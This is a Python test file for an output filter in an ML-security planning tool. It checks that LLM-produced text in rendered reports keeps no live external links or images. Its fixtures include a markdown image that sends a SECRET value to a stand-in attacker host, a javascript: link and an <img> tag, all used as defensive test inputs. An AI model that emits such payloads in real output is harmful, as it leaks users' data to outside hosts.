"""Output filter in core (Q1): filter_llm_text / escape_llm_text, and the guarantee that the
report markdown renders no live external link or image for any LLM or retrieved text field."""

from __future__ import annotations

import re

import contract_factories as f
import pytest

from mlsec_planner.agent.planner.autolink_check import autolinks
from mlsec_planner.agent.planner.quote_check import quote_failure_reason
from mlsec_planner.agent.planner.report_markdown import (
    escape_llm_text,
    filter_llm_text,
    render_report_markdown,
)
from mlsec_planner.security.output_filter import IMAGE_REMOVED, LINK_REMOVED

EVIL_IMG = "![x](https://evil.example/leak?q=SECRET)"
EVIL_LINK = "[click](javascript:alert(1))"
EVIL_URL = "https://evil.example/steal"
ARXIV = "[paper](https://arxiv.org/abs/2501.00001)"


def test_non_allowlisted_image_and_javascript_link_are_removed() -> None:
    out = filter_llm_text(f"a {EVIL_IMG} b {EVIL_LINK} c {EVIL_URL}")
    assert "evil.example" not in out and "javascript:" not in out
    assert IMAGE_REMOVED in out and "click" in out and LINK_REMOVED in out


def test_arxiv_links_are_kept() -> None:
    text = f"see {ARXIV} and https://arxiv.org/abs/2501.00002 and https://doi.org/10.1/x"
    assert filter_llm_text(text) == text


def test_escape_llm_text_filters_then_escapes() -> None:
    out = escape_llm_text(f"{EVIL_IMG} {ARXIV}")
    assert "evil.example" not in out and IMAGE_REMOVED in out
    assert "<" not in out.replace("\\<", "")
    assert "arxiv.org" in out  # kept, but escaped so it is not a live link


def evil_report():  # type: ignore[no-untyped-def]
    ev = f"{EVIL_IMG} {EVIL_LINK} <img src=https://evil.example/a> {EVIL_URL}"
    cw = f.closest_work_data(overlap=ev, difference=ev)
    cw["quotes"][0]["quote"] = f.QUOTE_A
    judgement = f.novelty_out(closest_work=[cw], reasoning=ev, open_gaps=[ev])
    plan = f.research_plan(
        idea=ev, plan=f.plan_out(restated_idea=ev + " restated idea padding", key_terms=[ev])
    )
    design = f.design()
    design = design.model_copy(
        update={
            "design": design.design.model_copy(
                update={"rationale": ev, "expected_outcome": ev, "falsified_if": ev}
            )
        }
    )
    critic = f.critic_report(findings=[f.critic_finding(message=ev)])
    return f.research_report(
        idea=ev,
        plans=[plan],
        assessment=f.assessment(judgement=judgement),
        design=design,
        critic=critic,
        warnings=[ev],
    )


def test_report_markdown_has_no_live_external_link_or_image() -> None:
    md_mod = pytest.importorskip("markdown_it")
    md = md_mod.MarkdownIt("gfm-like", {"linkify": False})
    html = md.render(render_report_markdown(evil_report()))
    assert "<img" not in html and "<a " not in html and "href=" not in html
    assert not re.search(r"<[^>]*evil\.example", html)
    # Chainlit's frontend links bare URLs after removing escapes: nothing left to link
    md_text = render_report_markdown(evil_report())
    prose = "\n".join(
        line for line in md_text.splitlines() if "```" not in line and "Config" not in line
    )
    assert autolinks(prose) == []


def test_filter_never_changes_stored_values_or_quote_verification() -> None:
    quote = f"see {EVIL_IMG} in the text"
    passage_text = f"intro. {quote} and more words follow here."
    assert quote_failure_reason(quote, passage_text) is None  # verbatim check on unfiltered text
    assert filter_llm_text(quote) != quote  # display copy differs
    assert quote_failure_reason(filter_llm_text(quote), passage_text) is not None
    report = evil_report()
    before = report.model_dump()
    render_report_markdown(report)
    assert report.model_dump() == before


def test_yaml_config_block_is_byte_identical_in_the_report() -> None:
    """Config YAML is fenced and not markdown: neither escaping nor filtering touches it, and
    the app must not run escape_llm_text over config values."""
    import yaml

    report = f.research_report()
    cfg = report.design.config  # type: ignore[union-attr]
    assert cfg is not None
    body = yaml.safe_dump(cfg.model_dump(mode="json"), sort_keys=False)
    md = render_report_markdown(report)
    assert f"```yaml\n{body.rstrip(chr(10))}\n```" in md
    # a URL value in a config would be altered by the filter, so it must stay out of the path
    url = "dataset: https://evil.example/d.csv"
    assert filter_llm_text(url) != url
